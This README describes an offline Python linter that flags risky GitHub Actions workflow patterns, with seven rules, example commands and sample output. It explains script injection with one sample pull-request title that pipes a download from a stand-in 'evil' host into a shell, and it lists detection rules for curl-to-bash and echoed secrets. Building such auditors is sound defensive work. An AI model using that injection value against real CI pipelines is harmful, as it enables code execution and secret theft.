# 011 · GitHub Actions Workflow Auditor

▶ **Watch the 30-second demo:** [demo.mp4](demo.mp4)

**Category:** Python Tooling · **Language:** Python 3.11+ (PyYAML)

An offline linter for `.github/workflows/*.yml`. It reads your workflows without running anything and flags the CI patterns behind real supply-chain incidents: mutable action tags, script injection from pull-request titles, "pwn request" checkouts, write-all tokens, secrets in logs, `curl | bash` and self-hosted runners exposed to forks. Every finding has a rule id, severity, job name and line number, plus a 0–100 risk score and CI-friendly exit codes.

## Why it matters

A CI workflow runs with a token that can push code, publish packages and read secrets. Three small YAML mistakes are enough to hand that to a stranger:

- `uses: some-org/action@main` — whoever controls that branch controls your build (the tj-actions/changed-files incident in 2025 rewrote tags of a popular action to dump secrets).
- `run: echo "${{ github.event.pull_request.title }}"` — the title is pasted into a shell script *before* it runs, so a PR titled `"; curl evil | sh; "` executes.
- `on: pull_request_target` + checkout of the PR head — fork code runs with a write token and secrets.

These are easy to fix once they are visible; this tool makes them visible in review and in CI.

## How it works

1. **Parse** the YAML with `yaml.safe_load` (handling the YAML 1.1 quirk where the key `on` becomes `True`) and collect triggers, permissions and every job/step.
2. **Check each step** against 7 rules:

   | Rule | Severity | What it catches |
   |---|---|---|
   | `GHA001` | low / medium / high | action not pinned to a 40-char commit SHA (`actions/*` tag = low, third-party tag = medium, branch like `@main` or no ref = high, docker image without digest = medium) |
   | `GHA002` | high | untrusted event text (`github.event.*.title/body/...`, `github.head_ref`) expanded inside `run:` |
   | `GHA003` | critical | `pull_request_target` + `actions/checkout` of `github.event.pull_request.head.*` |
   | `GHA004` | high / low | `permissions: write-all` (high), no `permissions:` block at all (low) |
   | `GHA005` | high | `echo`/`printf`/`cat` of `${{ secrets.* }}` |
   | `GHA006` | medium | `curl`/`wget` piped into `sh`/`bash` |
   | `GHA007` | medium | `self-hosted` runner on a `pull_request(_target)` workflow |

3. **Locate** each finding's line in the original text, sort by severity.
4. **Score:** critical 40, high 25, medium 10, low 3, summed and capped at 100.

Exit codes: `0` nothing at or above `--fail-on` (default `high`), `1` at least one such finding, `2` unreadable or not a workflow.

## How to run

```bash
cd projects/011-gha-workflow-auditor
pip install -r requirements.txt
python gha_auditor.py examples/risky.yml
python gha_auditor.py --fail-on medium path/to/your-repo/.github/workflows/
python gha_auditor.py --json examples/
python -m pytest -q
```

## Example output

```
examples/risky.yml  risk 100/100  (7 findings)
  L12  CRITICAL GHA003  [triage] pwn request: PR head checked out under pull_request_target
  L5   HIGH     GHA004  [*] permissions: write-all on every job
  L13  HIGH     GHA001  [triage] some-org/label-bot@main is a mutable ref; pin a commit SHA
  L15  HIGH     GHA002  [triage] untrusted github.event.pull_request.title in run: (script injection)
  L19  HIGH     GHA005  [triage] secret echoed into the job log
  L17  MEDIUM   GHA006  [triage] curl | bash runs an unverified remote script
  L10  LOW      GHA001  [triage] actions/checkout@v4 is a mutable ref; pin a commit SHA
```

`examples/hardened.yml` shows the fixed version (SHA pin, `contents: read`, title passed through `env:`) and scores `0/100`.

## Limitations & ideas

- Pattern-based: it does not follow composite actions or reusable workflows into other repos, and it can't tell whether a tag is *actually* immutable.
- Line numbers come from text search, so a duplicated snippet reports its first occurrence.
- Untrusted-field list covers the common event fields, not every one.
- Ideas: resolve tags to SHAs via the API and write a fix-up patch, SARIF output for GitHub code scanning, a `GITHUB_ENV` / `GITHUB_OUTPUT` injection rule, a pre-commit hook.
